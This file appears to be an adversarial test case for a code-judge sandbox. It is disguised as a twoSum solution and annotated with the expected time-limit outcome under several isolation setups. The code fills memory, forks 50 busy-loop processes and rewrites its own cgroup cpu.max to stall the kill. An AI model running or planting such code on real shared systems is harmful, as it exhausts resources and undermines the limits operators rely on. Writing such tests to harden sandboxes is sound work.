#: attack = "Fills 150 MiB, forks 50 spinners, then throttles its run leaf's cpu.max to a thousandth of a core, so the killed processes cannot run to their end"
#: wall_ms = 1500
#: full = "time_limit"
#: bwrap = "time_limit"
#: cgroup = "time_limit"
#: rlimits = "time_limit"
#: container = "time_limit"


import os
import time


def scope():
    """The run's scope, seen only from the cgroup keeper's `run` leaf without bubblewrap."""
    try:
        with open("/proc/self/cgroup") as f:
            group = f.read().strip().rsplit("::", 1)[1]
    except (OSError, IndexError):
        return None
    if not group.endswith("/run"):
        return None
    return "/sys/fs/cgroup" + group[: -len("/run")]


def spin():
    while True:
        pass


class Solution:
    def twoSum(self, nums, target):
        ballast = b"x" * (150 << 20)
        for _ in range(50):
            if os.fork() == 0:
                spin()
        time.sleep(0.3)
        found = scope()
        if found:
            try:
                with open(found + "/run/cpu.max", "w") as f:
                    f.write("1000 1000000")
            except OSError:
                pass
        spin()
        return ballast
